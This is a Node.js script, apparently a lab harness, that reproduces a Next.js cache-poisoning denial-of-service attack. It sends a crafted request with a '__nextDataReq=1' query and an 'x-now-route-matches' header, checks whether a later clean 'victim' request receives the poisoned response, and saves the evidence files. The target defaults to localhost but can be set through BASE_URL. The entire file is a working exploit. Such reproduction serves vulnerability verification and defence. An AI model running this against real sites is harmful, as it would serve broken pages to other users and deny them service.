import { createHash } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';

const baseUrl = process.env.BASE_URL || 'http://127.0.0.1:3007';
const evidenceDirectory = resolve(process.cwd(), process.env.EVIDENCE_DIR || 'evidence/dos-latest');

async function request(path, headers = {}) {
    const response = await fetch(`${baseUrl}${path}`, { headers });
    const body = await response.text();

    return {
        status: response.status,
        contentType: response.headers.get('content-type'),
        cacheControl: response.headers.get('cache-control'),
        body,
        digest: createHash('sha256').update(body).digest('hex')
    };
}

function extractRenderId(body) {
    const htmlMatch = body.match(/<dd id="render-id">([^<]+)<\/dd>/);
    if (htmlMatch) return htmlMatch[1];

    try {
        return JSON.parse(body).pageProps?.renderId || null;
    } catch {
        return null;
    }
}

function extractMarker(body) {
    const htmlMatch = body.match(/<dd id="marker">([^<]*)<\/dd>/);
    if (htmlMatch) return htmlMatch[1];

    try {
        return JSON.parse(body).pageProps?.requestMarker || null;
    } catch {
        return null;
    }
}

const baseline = await request('/dos', { 'user-agent': 'BASELINE' });
const poison = await request('/dos?__nextDataReq=1', {
    'x-now-route-matches': '1',
    'x-lab-marker': 'POISON-001',
    'user-agent': 'ATTACKER'
});
const victim = await request('/dos', { 'user-agent': 'CLEAN-VICTIM' });

const result = {
    baseUrl,
    nextVersion: process.env.NEXT_VERSION || 'unknown',
    runnerNodeVersion: process.version,
    runtimeNodeVersion: process.env.RUNTIME_NODE_VERSION || 'unknown',
    timestamp: new Date().toISOString(),
    externalCache: false,
    baseline: { ...baseline, body: undefined, renderId: extractRenderId(baseline.body) },
    poison: { ...poison, body: undefined, renderId: extractRenderId(poison.body) },
    victim: { ...victim, body: undefined, renderId: extractRenderId(victim.body) }
};

result.nativeReplay = Boolean(
    result.poison.renderId &&
    result.poison.renderId === result.victim.renderId &&
    extractMarker(victim.body) === 'POISON-001'
);

await mkdir(evidenceDirectory, { recursive: true });
await Promise.all([
    writeFile(join(evidenceDirectory, 'baseline-response.txt'), baseline.body),
    writeFile(join(evidenceDirectory, 'poison-response.txt'), poison.body),
    writeFile(join(evidenceDirectory, 'victim-response.txt'), victim.body),
    writeFile(join(evidenceDirectory, 'digest-summary.json'), `${JSON.stringify(result, null, 2)}\n`)
]);

console.log(JSON.stringify(result, null, 2));

if (!result.nativeReplay) {
    console.error('native-replay FAIL: clean request did not replay poison response');
    process.exit(1);
}

console.log('native-replay PASS: poison response replayed to clean request');
